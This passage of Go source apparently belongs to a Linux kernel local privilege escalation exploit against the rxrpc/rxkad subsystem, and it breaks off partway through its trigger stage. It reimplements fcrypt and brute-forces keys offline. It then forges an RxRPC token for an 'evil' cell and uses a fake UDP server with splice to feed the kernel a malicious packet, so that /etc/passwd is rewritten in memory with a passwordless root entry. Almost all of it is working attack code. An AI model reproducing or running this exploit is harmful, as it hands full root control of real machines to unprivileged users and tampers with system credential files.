	0x07, 0x2d, 0x8f, 0x80, 0x0f, 0xce, 0x0b, 0x5e, 0xb7, 0x5e, 0xac, 0x24, 0x94, 0x4a, 0x18, 0x15,
	0x05, 0xe8, 0x02, 0x77, 0xa9, 0xc7, 0x40, 0x45, 0x89, 0xd1, 0xea, 0xde, 0x0c, 0x79, 0x2a, 0x99,
	0x6c, 0x3e, 0x95, 0xdd, 0x8c, 0x7d, 0xad, 0x6f, 0xdc, 0xff, 0xfd, 0x62, 0x47, 0xb3, 0x21, 0x8a,
	0xec, 0x8e, 0x19, 0x18, 0xb4, 0x6e, 0x3d, 0xfd, 0x74, 0x54, 0x1e, 0x04, 0x85, 0xd8, 0xbc, 0x1f,
	0x56, 0xe7, 0x3a, 0x56, 0x67, 0xd6, 0xc8, 0xa5, 0xf3, 0x8e, 0xde, 0xae, 0x37, 0x49, 0xb7, 0xfa,
	0xc8, 0xf4, 0x1f, 0xe0, 0x2a, 0x9b, 0x15, 0xd1, 0x34, 0x0e, 0xb5, 0xe0, 0x44, 0x78, 0x84, 0x59,
	0x56, 0x68, 0x77, 0xa5, 0x14, 0x06, 0xf5, 0x2f, 0x8c, 0x8a, 0x73, 0x80, 0x76, 0xb4, 0x10, 0x86,
}

var fcSbox3Raw = [256]uint8{
	0xa9, 0x2a, 0x48, 0x51, 0x84, 0x7e, 0x49, 0xe2, 0xb5, 0xb7, 0x42, 0x33, 0x7d, 0x5d, 0xa6, 0x12,
	0x44, 0x48, 0x6d, 0x28, 0xaa, 0x20, 0x6d, 0x57, 0xd6, 0x6b, 0x5d, 0x72, 0xf0, 0x92, 0x5a, 0x1b,
	0x53, 0x80, 0x24, 0x70, 0x9a, 0xcc, 0xa7, 0x66, 0xa1, 0x01, 0xa5, 0x41, 0x97, 0x41, 0x31, 0x82,
	0xf1, 0x14, 0xcf, 0x53, 0x0d, 0xa0, 0x10, 0xcc, 0x2a, 0x7d, 0xd2, 0xbf, 0x4b, 0x1a, 0xdb, 0x16,
	0x47, 0xf6, 0x51, 0x36, 0xed, 0xf3, 0xb9, 0x1a, 0xa7, 0xdf, 0x29, 0x43, 0x01, 0x54, 0x70, 0xa4,
	0xbf, 0xd4, 0x0b, 0x53, 0x44, 0x60, 0x9e, 0x23, 0xa1, 0x18, 0x68, 0x4f, 0xf0, 0x2f, 0x82, 0xc2,
	0x2a, 0x41, 0xb2, 0x42, 0x0c, 0xed, 0x0c, 0x1d, 0x13, 0x3a, 0x3c, 0x6e, 0x35, 0xdc, 0x60, 0x65,
	0x85, 0xe9, 0x64, 0x02, 0x9a, 0x3f, 0x9f, 0x87, 0x96, 0xdf, 0xbe, 0xf2, 0xcb, 0xe5, 0x6c, 0xd4,
	0x5a, 0x83, 0xbf, 0x92, 0x1b, 0x94, 0x00, 0x42, 0xcf, 0x4b, 0x00, 0x75, 0xba, 0x8f, 0x76, 0x5f,
	0x5d, 0x3a, 0x4d, 0x09, 0x12, 0x08, 0x38, 0x95, 0x17, 0xe4, 0x01, 0x1d, 0x4c, 0xa9, 0xcc, 0x85,
	0x82, 0x4c, 0x9d, 0x2f, 0x3b, 0x66, 0xa1, 0x34, 0x10, 0xcd, 0x59, 0x89, 0xa5, 0x31, 0xcf, 0x05,
	0xc8, 0x84, 0xfa, 0xc7, 0xba, 0x4e, 0x8b, 0x1a, 0x19, 0xf1, 0xa1, 0x3b, 0x18, 0x12, 0x17, 0xb0,
	0x98, 0x8d, 0x0b, 0x23, 0xc3, 0x3a, 0x2d, 0x20, 0xdf, 0x13, 0xa0, 0xa8, 0x4c, 0x0d, 0x6c, 0x2f,
	0x47, 0x13, 0x13, 0x52, 0x1f, 0x2d, 0xf5, 0x79, 0x3d, 0xa2, 0x54, 0xbd, 0x69, 0xc8, 0x6b, 0xf3,
	0x05, 0x28, 0xf1, 0x16, 0x46, 0x40, 0xb0, 0x11, 0xd3, 0xb7, 0x95, 0x49, 0xcf, 0xc3, 0x1d, 0x8f,
	0xd8, 0xe1, 0x73, 0xdb, 0xad, 0xc8, 0xc9, 0xa9, 0xa1, 0xc2, 0xc5, 0xe3, 0xba, 0xfc, 0x0e, 0x25,
}

// htobe32 for uint32 — converts from host (little-endian on amd64) to big-endian.
func htobe32(v uint32) uint32 {
	b := make([]byte, 4)
	binary.LittleEndian.PutUint32(b, v)
	return binary.BigEndian.Uint32(b)
}

func fcryptInitSboxes() {
	for i := 0; i < 256; i++ {
		fcSbox0[i] = htobe32(uint32(fcSbox0Raw[i]) << 3)
		fcSbox1[i] = htobe32((uint32(fcSbox1Raw[i]&0x1f) << 27) | (uint32(fcSbox1Raw[i]) >> 5))
		fcSbox2[i] = htobe32(uint32(fcSbox2Raw[i]) << 11)
		fcSbox3[i] = htobe32(uint32(fcSbox3Raw[i]) << 19)
	}
}

func fcRor56(k uint64, n uint) uint64 {
	return (k >> n) | ((k & ((1 << n) - 1)) << (56 - n))
}

type fcryptUctx struct {
	sched [16]uint32
}

func fcryptUserSetkey(ctx *fcryptUctx, key []byte) {
	var k uint64
	for i := 0; i < 8; i++ {
		k <<= 7
		k |= uint64(key[i] >> 1)
	}

	for i := 0; i < 15; i++ {
		ctx.sched[i] = htobe32(uint32(k))
		k = fcRor56(k, 11)
	}
	ctx.sched[15] = htobe32(uint32(k))
}

func fcF(sched, R uint32) uint32 {
	// union trick: XOR sched^R, then look up 4 bytes in sboxes
	x := sched ^ R
	// Extract bytes in memory order (little-endian)
	b0 := byte(x)
	b1 := byte(x >> 8)
	b2 := byte(x >> 16)
	b3 := byte(x >> 24)
	return fcSbox0[b0] ^ fcSbox1[b1] ^ fcSbox2[b2] ^ fcSbox3[b3]
}

func fcryptUserDecrypt(ctx *fcryptUctx, in []byte) [8]byte {
	L := binary.LittleEndian.Uint32(in[0:])
	R := binary.LittleEndian.Uint32(in[4:])

	// 16-round Feistel decrypt (reverse order)
	R ^= fcF(ctx.sched[0xf], L)
	L ^= fcF(ctx.sched[0xe], R)
	R ^= fcF(ctx.sched[0xd], L)
	L ^= fcF(ctx.sched[0xc], R)
	R ^= fcF(ctx.sched[0xb], L)
	L ^= fcF(ctx.sched[0xa], R)
	R ^= fcF(ctx.sched[0x9], L)
	L ^= fcF(ctx.sched[0x8], R)
	R ^= fcF(ctx.sched[0x7], L)
	L ^= fcF(ctx.sched[0x6], R)
	R ^= fcF(ctx.sched[0x5], L)
	L ^= fcF(ctx.sched[0x4], R)
	R ^= fcF(ctx.sched[0x3], L)
	L ^= fcF(ctx.sched[0x2], R)
	R ^= fcF(ctx.sched[0x1], L)
	L ^= fcF(ctx.sched[0x0], R)

	var out [8]byte
	binary.LittleEndian.PutUint32(out[0:], L)
	binary.LittleEndian.PutUint32(out[4:], R)
	return out
}

// ─── fcrypt predicate checks ───────────────────────────────────────────

func fcCheckPANullok(p []byte) bool {
	return p[0] == ':' && p[1] == ':'
}

func fcCheckPBNullok(p []byte) bool {
	return p[0] == '0' && p[1] == ':'
}

func fcCheckPCNullok(p []byte) bool {
	if p[0] != '0' || p[1] != ':' || p[7] != ':' {
		return false
	}
	for i := 2; i < 7; i++ {
		if p[i] == ':' || p[i] == 0 || p[i] == '\n' {
			return false
		}
	}
	return true
}

// ─── splitmix64 PRNG ───────────────────────────────────────────────────

func fcSplitmix64(s *uint64) uint64 {
	*s += 0x9E3779B97F4A7C15
	z := *s
	z = (z ^ (z >> 30)) * 0xBF58476D1CE4E5B9
	z = (z ^ (z >> 27)) * 0x94D049BB133111EB
	return z ^ (z >> 31)
}

// ─── Generic offline brute-force ───────────────────────────────────────

type pcheckFn func([]byte) bool

func findKOfflineGeneric(C []byte, maxIters uint64, check pcheckFn,
	seedInit uint64, label string) ([]byte, []byte, error) {

	var ctx fcryptUctx
	var seed uint64 = seedInit
	start := time.Now()

	for iter := uint64(0); iter < maxIters; iter++ {
		r := fcSplitmix64(&seed)
		var K [8]byte
		binary.LittleEndian.PutUint64(K[:], r)

		fcryptUserSetkey(&ctx, K[:])
		P := fcryptUserDecrypt(&ctx, C)

		if check(P[:]) {
			dt := time.Since(start).Seconds()
			dbgf("%s found after %d iters in %.2fs (%.2fM/s) K=%02x P=%02x",
				label, iter, dt, float64(iter)/dt/1e6, K[:4], P[:4])
			outK := make([]byte, 8)
			outP := make([]byte, 8)
			copy(outK, K[:])
			copy(outP, P[:])
			return outK, outP, nil
		}

		if iter&0x3ffffff == 0 && iter > 0 {
			dt := time.Since(start).Seconds()
			fmt.Fprintf(os.Stderr, "  [%s %.1fs] iter=%d (%.2fM/s)\n",
				label, dt, iter, float64(iter)/dt/1e6)
		}
	}
	return nil, nil, fmt.Errorf("%s search exhausted", label)
}

// ─── AF_ALG pcbc(fcrypt) helpers ───────────────────────────────────────

type sockaddrALG struct {
	Family uint16
	Type   [14]byte
	Feat   uint32
	Mask   uint32
	Name   [64]byte
}

func algOpenPcbcFcrypt(key []byte) (int, error) {
	s, err := rawSocket(afALG, sockSeqPkg, 0)
	if err != nil {
		return -1, err
	}
	var sa sockaddrALG
	sa.Family = afALG
	copy(sa.Type[:], []byte("skcipher"))
	copy(sa.Name[:], []byte("pcbc(fcrypt)"))
	if err := rawBind(s, unsafe.Pointer(&sa), unsafe.Sizeof(sa)); err != nil {
		syscall.Close(s)
		return -1, err
	}
	_, _, errno := syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(s), solALG, algSetKey,
		uintptr(unsafe.Pointer(&key[0])), uintptr(len(key)), 0)
	if errno != 0 {
		syscall.Close(s)
		return -1, fmt.Errorf("ALG_SET_KEY: %w", errno)
	}
	return s, nil
}

func algOp(algFD int, op int, iv []byte, in []byte) ([]byte, error) {
	opFD, err := rawAccept(algFD)
	if err != nil {
		return nil, err
	}
	defer syscall.Close(opFD)

	// Build cmsg: ALG_SET_OP + ALG_SET_IV
	cmsg := make([]byte, 0, 256)

	// CMSG for ALG_SET_OP
	cmsgSpace1 := (16 + 4 + 8 - 1) &^ (8 - 1) // CMSG_SPACE(4)
	cmsg = append(cmsg, make([]byte, cmsgSpace1)...)
	binary.LittleEndian.PutUint64(cmsg[0:], uint64(20))     // cmsg_len = CMSG_LEN(4)
	binary.LittleEndian.PutUint32(cmsg[8:], solALG)         // level
	binary.LittleEndian.PutUint32(cmsg[12:], algSetOp)      // type
	binary.LittleEndian.PutUint32(cmsg[16:], uint32(op))    // data

	// CMSG for ALG_SET_IV (af_alg_iv: 4-byte ivlen + 8-byte iv)
	ivPayload := make([]byte, 4+8)
	binary.LittleEndian.PutUint32(ivPayload, 8)
	copy(ivPayload[4:], iv)
	cmsgSpace2 := (16 + len(ivPayload) + 8 - 1) &^ (8 - 1)
	cmsgStart2 := len(cmsg)
	cmsg = append(cmsg, make([]byte, cmsgSpace2)...)
	off2 := cmsgStart2
	binary.LittleEndian.PutUint64(cmsg[off2:], uint64(16+len(ivPayload))) // cmsg_len
	binary.LittleEndian.PutUint32(cmsg[off2+8:], solALG)
	binary.LittleEndian.PutUint32(cmsg[off2+12:], algSetIV)
	copy(cmsg[off2+16:], ivPayload)

	var iov syscall.Iovec
	iov.Base = &in[0]
	iov.SetLen(len(in))

	var msg syscall.Msghdr
	msg.Iov = &iov
	msg.Iovlen = 1
	msg.Control = &cmsg[0]
	msg.SetControllen(len(cmsg))

	_, _, errno := syscall.Syscall(syscall.SYS_SENDMSG,
		uintptr(opFD), uintptr(unsafe.Pointer(&msg)), 0)
	if errno != 0 {
		return nil, fmt.Errorf("AF_ALG sendmsg: %w", errno)
	}

	out := make([]byte, len(in))
	_, err = syscall.Read(opFD, out)
	if err != nil {
		return nil, fmt.Errorf("AF_ALG read: %w", err)
	}
	return out, nil
}

func computeCsumIV(epoch, cid, secIx uint32, key []byte) ([]byte, error) {
	algFD, err := algOpenPcbcFcrypt(key)
	if err != nil {
		return nil, err
	}
	defer syscall.Close(algFD)

	in := make([]byte, 16)
	binary.BigEndian.PutUint32(in[0:], epoch)
	binary.BigEndian.PutUint32(in[4:], cid)
	// in[8:12] = 0
	binary.BigEndian.PutUint32(in[12:], secIx)

	out, err := algOp(algFD, algOpEnc, key, in)
	if err != nil {
		return nil, err
	}
	return out[8:], nil
}

func computeCksum(cid, callID, seq uint32, key []byte, csumIV []byte) (uint16, error) {
	algFD, err := algOpenPcbcFcrypt(key)
	if err != nil {
		return 0, err
	}
	defer syscall.Close(algFD)

	x := (cid & rxChannelMask) << (32 - rxCIDShift)
	x |= seq & 0x3fffffff

	in := make([]byte, 8)
	binary.BigEndian.PutUint32(in[0:], callID)
	binary.BigEndian.PutUint32(in[4:], x)

	out, err := algOp(algFD, algOpEnc, csumIV, in)
	if err != nil {
		return 0, err
	}
	y := binary.BigEndian.Uint32(out[4:])
	v := uint16((y >> 16) & 0xffff)
	if v == 0 {
		v = 1
	}
	return v, nil
}

// ─── RxRPC key/token building ──────────────────────────────────────────

var sessionKey = [8]byte{0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}

func buildRxRPCV1Token() []byte {
	now := uint32(time.Now().Unix())
	expires := now + 86400
	cell := "evil"
	clen := len(cell)

	p := make([]byte, 0, 256)
	// flags
	p = appendU32BE(p, 0)
	// cell length
	p = appendU32BE(p, uint32(clen))
	// cell + padding
	p = append(p, cell...)
	pad := (4 - (clen & 3)) & 3
	for i := 0; i < pad; i++ {
		p = append(p, 0)
	}
	// ntoken
	p = appendU32BE(p, 1)
	// toklen placeholder
	tokLenOff := len(p)
	p = appendU32BE(p, 0)
	tokStart := len(p)
	// sec_ix
	p = appendU32BE(p, 2)
	// vice_id
	p = appendU32BE(p, 0)
	// kvno
	p = appendU32BE(p, 1)
	// session_key
	p = append(p, sessionKey[:]...)
	// timestamps
	p = appendU32BE(p, now)
	p = appendU32BE(p, expires)
	// primary_flag
	p = appendU32BE(p, 1)
	// ticket_len
	p = appendU32BE(p, 8)
	// ticket
	for i := 0; i < 8; i++ {
		p = append(p, 0xCC)
	}
	// fix toklen
	tokLen := uint32(len(p) - tokStart)
	binary.BigEndian.PutUint32(p[tokLenOff:], tokLen)
	return p
}

func appendU32BE(b []byte, v uint32) []byte {
	return append(b, byte(v>>24), byte(v>>16), byte(v>>8), byte(v))
}

func addRxRPCKey(desc string) (int64, error) {
	token := buildRxRPCV1Token()
	return rawAddKey("rxrpc", desc, token, keySpecProcessKeyring)
}

// ─── RxRPC client setup ────────────────────────────────────────────────

// sockaddrRxRPC — for AF_RXRPC bind/connect.
type sockaddrRxRPC struct {
	SRXFamily   uint16
	Service     uint16
	TransportTy uint16
	TransportLn uint16
	// embedded sockaddr_in: family(2), port(2), addr(4), zero(8)
	TransFamily uint16
	TransPort   uint16
	TransAddr   uint32
	TransZero   [8]byte
}

func setupRxRPCClient(localPort uint16, keyName string) (int, error) {
	fd, err := rawSocket(afRXRPC, sockDGRAM, afInet)
	if err != nil {
		return -1, err
	}

	// setsockopt SOL_RXRPC RXRPC_SECURITY_KEY
	cKey := append([]byte(keyName), 0)
	_, _, errno := syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(fd), solRXRPC, rxSecurityKey,
		uintptr(unsafe.Pointer(&cKey[0])), uintptr(len(cKey)), 0)
	if errno != 0 {
		syscall.Close(fd)
		return -1, fmt.Errorf("SECURITY_KEY: %w", errno)
	}

	minLevel := int32(rxSecurityAuth)
	_, _, errno = syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(fd), solRXRPC, rxMinSecurityLevel,
		uintptr(unsafe.Pointer(&minLevel)), unsafe.Sizeof(minLevel), 0)
	if errno != 0 {
		syscall.Close(fd)
		return -1, fmt.Errorf("MIN_SECURITY_LEVEL: %w", errno)
	}

	var srx sockaddrRxRPC
	srx.SRXFamily = afRXRPC
	srx.Service = 0
	srx.TransportTy = sockDGRAM
	srx.TransportLn = 16
	srx.TransFamily = afInet
	srx.TransPort = htons(localPort)
	srx.TransAddr = htonl(0x7F000001)

	if err := rawBind(fd, unsafe.Pointer(&srx), unsafe.Sizeof(srx)); err != nil {
		syscall.Close(fd)
		return -1, err
	}
	return fd, nil
}

func rxrpcClientInitiateCall(cliFD int, srvPort, serviceID uint16, userCallID uint64) error {
	data := []byte("PINGPING")

	var srx sockaddrRxRPC
	srx.SRXFamily = afRXRPC
	srx.Service = serviceID
	srx.TransportTy = sockDGRAM
	srx.TransportLn = 16
	srx.TransFamily = afInet
	srx.TransPort = htons(srvPort)
	srx.TransAddr = htonl(0x7F000001)

	// cmsg for RXRPC_USER_CALL_ID
	cmsg := make([]byte, 24) // CMSG_SPACE(8)
	binary.LittleEndian.PutUint64(cmsg[0:], 24) // cmsg_len = CMSG_LEN(8)
	binary.LittleEndian.PutUint32(cmsg[8:], solRXRPC)
	binary.LittleEndian.PutUint32(cmsg[12:], rxUserCallID)
	binary.LittleEndian.PutUint64(cmsg[16:], userCallID)

	var iov syscall.Iovec
	iov.Base = &data[0]
	iov.SetLen(len(data))

	var msg syscall.Msghdr
	msg.Name = (*byte)(unsafe.Pointer(&srx))
	msg.Namelen = uint32(unsafe.Sizeof(srx))
	msg.Iov = &iov
	msg.Iovlen = 1
	msg.Control = &cmsg[0]
	msg.SetControllen(len(cmsg))

	// set nonblock temporarily
	rawFlags, _, _ := syscall.Syscall(syscall.SYS_FCNTL, uintptr(cliFD), syscall.F_GETFL, 0)
	syscall.Syscall(syscall.SYS_FCNTL, uintptr(cliFD), syscall.F_SETFL, rawFlags|syscall.O_NONBLOCK)

	_, _, errno := syscall.Syscall(syscall.SYS_SENDMSG,
		uintptr(cliFD), uintptr(unsafe.Pointer(&msg)), 0)

	syscall.Syscall(syscall.SYS_FCNTL, uintptr(cliFD), syscall.F_SETFL, rawFlags)

	if errno != 0 {
		if errno == syscall.EAGAIN || errno == syscall.EWOULDBLOCK {
			return nil
		}
		return fmt.Errorf("client sendmsg: %w", errno)
	}
	return nil
}

// ─── UDP fake server ───────────────────────────────────────────────────

func setupUDPServer(port uint16) (int, error) {
	s, err := rawSocket(afInet, sockDGRAM, 0)
	if err != nil {
		return -1, err
	}
	var sa [16]byte
	sa[0] = afInet
	binary.BigEndian.PutUint16(sa[2:], port)
	binary.BigEndian.PutUint32(sa[4:], 0x7F000001)
	if err := rawBind(s, unsafe.Pointer(&sa), 16); err != nil {
		syscall.Close(s)
		return -1, err
	}
	return s, nil
}

func udpRecvTo(s int, buf []byte, timeout time.Duration) (int, [16]byte, error) {
	var cliAddr [16]byte

	var pfd [1]pollFd
	pfd[0].Fd = int32(s)
	pfd[0].Events = pollIN

	ts := syscall.NsecToTimespec(timeout.Nanoseconds())
	_, _, errno := syscall.Syscall6(271, // SYS_PPOLL on amd64
		uintptr(unsafe.Pointer(&pfd[0])), 1,
		uintptr(unsafe.Pointer(&ts)), 0, 0, 0)
	if errno != 0 || pfd[0].Revents&pollIN == 0 {
		return -1, cliAddr, fmt.Errorf("timeout")
	}

	var iov syscall.Iovec
	iov.Base = &buf[0]
	iov.SetLen(len(buf))
	var msg syscall.Msghdr
	msg.Iov = &iov
	msg.Iovlen = 1
	msg.Name = (*byte)(unsafe.Pointer(&cliAddr))
	msg.Namelen = 16

	r, _, errno := syscall.Syscall(syscall.SYS_RECVMSG,
		uintptr(s), uintptr(unsafe.Pointer(&msg)), 0)
	if errno != 0 {
		return -1, cliAddr, errno
	}
	return int(r), cliAddr, nil
}

// ─── RxRPC trigger sequence ────────────────────────────────────────────

var triggerSeq = 0

func doOneTrigger(targetFD int, spliceOff int64, spliceLen int) error {
	triggerSeq++
	keyName := fmt.Sprintf("evil%d", triggerSeq)

	key, err := addRxRPCKey(keyName)
	if err != nil {
		if triggerSeq < 5 {
			warnf("add_rxrpc_key(%s): %v", keyName, err)
		}
		return err
	}
	defer rawKeyctl(3, uintptr(key)) // KEYCTL_INVALIDATE

	portS := uint16(7777 + (triggerSeq*2)%200)
	portC := portS + 1
	svcID := uint16(1234)

	udpSrv, err := setupUDPServer(portS)
	if err != nil {
		if triggerSeq < 5 {
			warnf("setup_udp_server(%d): %v", portS, err)
		}
		return err
	}
	defer syscall.Close(udpSrv)

	cliFD, err := setupRxRPCClient(portC, keyName)
	if err != nil {
		if triggerSeq < 5 {
			warnf("setup_rxrpc_client: %v", err)
		}
		return err
	}
	defer syscall.Close(cliFD)

	if err := rxrpcClientInitiateCall(cliFD, portS, svcID, 0xDEAD); err != nil {
		if triggerSeq < 5 {
			warnf("initiate_call: %v", err)
		}
		return err
	}

	// Receive client's initial packet
	pkt := make([]byte, 2048)
	n, cliAddr, err := udpRecvTo(udpSrv, pkt, 1500*time.Millisecond)
	if err != nil || n < 28 {
		if triggerSeq < 5 {
			warnf("udp_recv_to: n=%d err=%v", n, err)
		}
		return fmt.Errorf("no client packet")
	}

	whdr := parseWireHeader(pkt[:n])
	epoch := whdr.Epoch
	cid := whdr.CID
	callN := whdr.CallNumber
	svcIn := whdr.ServiceID
	cliPort := binary.BigEndian.Uint16(cliAddr[2:])

	// Send CHALLENGE
	chal := make([]byte, 28+16) // wire header + rxkad_challenge
	binary.BigEndian.PutUint32(chal[0:], epoch)
	binary.BigEndian.PutUint32(chal[4:], cid)
	// callNumber=0, seq=0
	binary.BigEndian.PutUint32(chal[16:], 0x10000) // serial
	chal[20] = rxTypeChallenge
	chal[23] = 2 // securityIndex
	binary.BigEndian.PutUint16(chal[26:], svcIn)
	// rxkad_challenge at offset 28
	binary.BigEndian.PutUint32(chal[28:], 2)          // version
	binary.BigEndian.PutUint32(chal[32:], 0xDEADBEEF) // nonce
	binary.BigEndian.PutUint32(chal[36:], 1)          // min_level

	var to [16]byte
	to[0] = afInet
	binary.BigEndian.PutUint16(to[2:], cliPort)
	binary.BigEndian.PutUint32(to[4:], 0x7F000001)
	_, _, errno := syscall.Syscall6(syscall.SYS_SENDTO,
		uintptr(udpSrv), uintptr(unsafe.Pointer(&chal[0])),
		uintptr(len(chal)), 0,
		uintptr(unsafe.Pointer(&to)), 16)
	if errno != 0 {
		return fmt.Errorf("sendto CHALLENGE: %w", errno)
	}

	// Drain RESPONSE (best-effort)
	for i := 0; i < 4; i++ {
		drainBuf := make([]byte, 2048)
		_, _, err := udpRecvTo(udpSrv, drainBuf, 500*time.Millisecond)
		if err != nil {
			break
		}
	}

	// Compute csum_iv and cksum
	csumIV, err := computeCsumIV(epoch, cid, 2, sessionKey[:])
	if err != nil {
		return fmt.Errorf("compute_csum_iv: %w", err)
	}
	cksum, err := computeCksum(cid, callN, 1, sessionKey[:], csumIV)
	if err != nil {
		return fmt.Errorf("compute_cksum: %w", err)
	}

	// Build malicious DATA header
	mal := rxrpcWireHeader{
		Epoch:       epoch,
		CID:         cid,
		CallNumber:  callN,
		Seq:         1,
		Serial:      0x42000,
		Type:        rxTypeData,
		Flags:       rxLastPacket,
		SecurityIdx: 2,
		Cksum:       cksum,
		ServiceID:   svcIn,
	}
	malBytes := mal.Marshal()

	// Connect udp_srv → client port
	var dst [16]byte
	dst[0] = afInet
	binary.BigEndian.PutUint16(dst[2:], cliPort)
	binary.BigEndian.PutUint32(dst[4:], 0x7F000001)
	if err := rawConnect(udpSrv, unsafe.Pointer(&dst), 16); err != nil {
		return err
	}

	// Pipe + vmsplice header + splice file → pipe → udp_srv
	pfd := [2]int{}
	if err := syscall.Pipe(pfd[:]); err != nil {
		return err
	}

	var viv syscall.Iovec
	viv.Base = &malBytes[0]
	viv.SetLen(len(malBytes))
	if _, err := rawVmsplice(pfd[1], []syscall.Iovec{viv}, 0); err != nil {
		syscall.Close(pfd[0])
		syscall.Close(pfd[1])
		return err
	}

	off := spliceOff
	if _, err := rawSplice(targetFD, &off, pfd[1], nil, uintptr(spliceLen), spliceFNonblock); err != nil {
		syscall.Close(pfd[0])
		syscall.Close(pfd[1])
		return err
	}

	_, _ = rawSplice(pfd[0], nil, udpSrv, nil, uintptr(len(malBytes)+spliceLen), 0)
	syscall.Close(pfd[0])
	syscall.Close(pfd[1])

	// recvmsg on cliFD to trigger kernel verify_packet path
	rawFlags, _, _ := syscall.Syscall(syscall.SYS_FCNTL, uintptr(cliFD), syscall.F_GETFL, 0)
	syscall.Syscall(syscall.SYS_FCNTL, uintptr(cliFD), syscall.F_SETFL, rawFlags|syscall.O_NONBLOCK)
	for round := 0; round < 5; round++ {
		rb := make([]byte, 2048)
		var iov syscall.Iovec
		iov.Base = &rb[0]
		iov.SetLen(len(rb))
		var msg syscall.Msghdr
		msg.Iov = &iov
		msg.Iovlen = 1
		r, _, errno := syscall.Syscall(syscall.SYS_RECVMSG,
			uintptr(cliFD), uintptr(unsafe.Pointer(&msg)), 0)
		if int(r) > 0 {
			break
		}
		if errno == syscall.EAGAIN || errno == syscall.EWOULDBLOCK {
			time.Sleep(20 * time.Millisecond)
		} else {
			break
		}
	}
	syscall.Syscall(syscall.SYS_FCNTL, uintptr(cliFD), syscall.F_SETFL, rawFlags)
	return nil
}

// ─── RxRPC LPE main ────────────────────────────────────────────────────

func rxrpclLPEMain() error {
	fmt.Fprintf(os.Stderr, "\n=== rxrpc/rxkad LPE EXPLOIT (uid=1000 → root) ===\n")
	fmt.Fprintf(os.Stderr, "[*] uid=%d euid=%d gid=%d\n",
		os.Getuid(), os.Geteuid(), os.Getgid())

	// Optional unshare
	if os.Getenv("POC_NO_UNSHARE") != "1" {
		if os.Getenv("POC_UNSHARE") == "1" {
			if err := doUnshareUsernsNetns(); err != nil {
				return err
			}
		}
	}

	// Autoload rxrpc module
	{
		dummy, err := rawSocket(afRXRPC, sockDGRAM, afInet)
		if err != nil {
			warnf("socket(AF_RXRPC): %v", err)
			return err
		}
		syscall.Close(dummy)
		logf("rxrpc module autoloaded via dummy socket")
	}

	// Open target
	target := os.Getenv("POC_TARGET_FILE")
	if target == "" {
		target = "/etc/passwd"
	}

	rfd, err := syscall.Open(target, syscall.O_RDONLY, 0)
	if err != nil {
		return fmt.Errorf("open %s: %w", target, err)
	}
	defer syscall.Close(rfd)

	// mmap first page
	var st syscall.Stat_t
	if err := syscall.Fstat(rfd, &st); err != nil {
		return fmt.Errorf("fstat: %w", err)
	}
	mapLen := int(st.Size)
	if mapLen > 4096 {
		mapLen = 4096
	}
	mapData, err := syscall.Mmap(rfd, 0, mapLen, syscall.PROT_READ, syscall.MAP_SHARED)
	if err != nil {
		return fmt.Errorf("mmap: %w", err)
	}
	defer syscall.Munmap(mapData)

	// Check if already patched
	if string(mapData[:9]) == "root::0:0" {
		logf("/etc/passwd already patched")
		return nil
	}

	logf("target %s opened, size mapped 4096 bytes", target)

	// Read ciphertexts at offsets 4, 6, 8
	var Ca, Cb, Cc [8]byte
	if _, err := syscall.Pread(rfd, Ca[:], 4); err != nil {
		return err
	}
	if _, err := syscall.Pread(rfd, Cb[:], 6); err != nil {
		return err
	}
	if _, err := syscall.Pread(rfd, Cc[:], 8); err != nil {
		return err
	}

	logf("Ca @ 4:  %02x", Ca[:])
	logf("Cb @ 6:  %02x", Cb[:])
	logf("Cc @ 8:  %02x", Cc[:])

	fcryptInitSboxes()

	// Self-test
	{
		var ctx fcryptUctx
		var z [8]byte
		cv := [8]byte{0x0E, 0x09, 0x00, 0xC7, 0x3E, 0xF7, 0xED, 0x41}
		fcryptUserSetkey(&ctx, z[:])
		pv := fcryptUserDecrypt(&ctx, cv[:])
		if pv != z {
			warnf("fcrypt selftest FAILED")
			return fmt.Errorf("selftest")
		}
	}
	logf("fcrypt selftest OK")

	// Brute-force K_A, K_B, K_C
	maxIters := uint64(10_000_000_000)
	if e := os.Getenv("LPE_MAX_ITERS"); e != "" {
		fmt.Sscanf(e, "%d", &maxIters)
	}
	seedBase := uint64(time.Now().Unix())*0x100000001 ^ uint64(os.Getpid())
	if e := os.Getenv("LPE_SEED"); e != "" {
		fmt.Sscanf(e, "%d", &seedBase)
	}

	// Stage 1a: K_A
	fmt.Fprintf(os.Stderr, "\n=== STAGE 1a: search K_A (chars 4-5 := \"::\") ===\n")
	Ka, PaOut, err := findKOfflineGeneric(Ca[:], maxIters, fcCheckPANullok, seedBase, "K_A")
	if err != nil {
		return err
	}

	// Chained ciphertext: Cb_actual = Pa[2:8] || Cb[6:8]
	var CbActual [8]byte
	copy(CbActual[:6], PaOut[2:])
	copy(CbActual[6:], Cb[6:])
	logf("Cb_actual = %02x", CbActual[:])

	// Stage 1b: K_B
	fmt.Fprintf(os.Stderr, "\n=== STAGE 1b: search K_B (chars 6-7 := \"0:\") ===\n")
	Kb, PbOut, err := findKOfflineGeneric(CbActual[:], maxIters, fcCheckPBNullok,
		seedBase^0xa5a5a5a5a5a5a5a5, "K_B")
	if err != nil {
		return err
	}

	// Chained ciphertext: Cc_actual = Pb[2:8] || Cc[6:8]
	var CcActual [8]byte
	copy(CcActual[:6], PbOut[2:])
	copy(CcActual[6:], Cc[6:])
	logf("Cc_actual = %02x", CcActual[:])

	// Stage 1c: K_C
	fmt.Fprintf(os.Stderr, "\n=== STAGE 1c: search K_C (chars 8-15 := \"0:GGGGGG:\") ===\n")
	Kc, PcOut, err := findKOfflineGeneric(CcActual[:], maxIters, fcCheckPCNullok,
		seedBase^0x5a5a5a5a5a5a5a5a, "K_C")
	if err != nil {
		return err
	}

	_ = PcOut
	fmt.Fprintf(os.Stderr, "\n[+] Predicted post-corruption /etc/passwd line 1:\n    \"root::0:0:GGGGGG:/root:/bin/bash\"\n")

	// Stage 2: kernel triggers A → B → C
	fmt.Fprintf(os.Stderr, "\n=== STAGE 2a: kernel trigger A @ off 4 ===\n")
	copy(sessionKey[:], Ka)
	if err := doOneTrigger(rfd, 4, 8); err != nil {
		return fmt.Errorf("trigger A: %w", err)
	}

	fmt.Fprintf(os.Stderr, "\n=== STAGE 2b: kernel trigger B @ off 6 ===\n")
	copy(sessionKey[:], Kb)
	if err := doOneTrigger(rfd, 6, 8); err != nil {
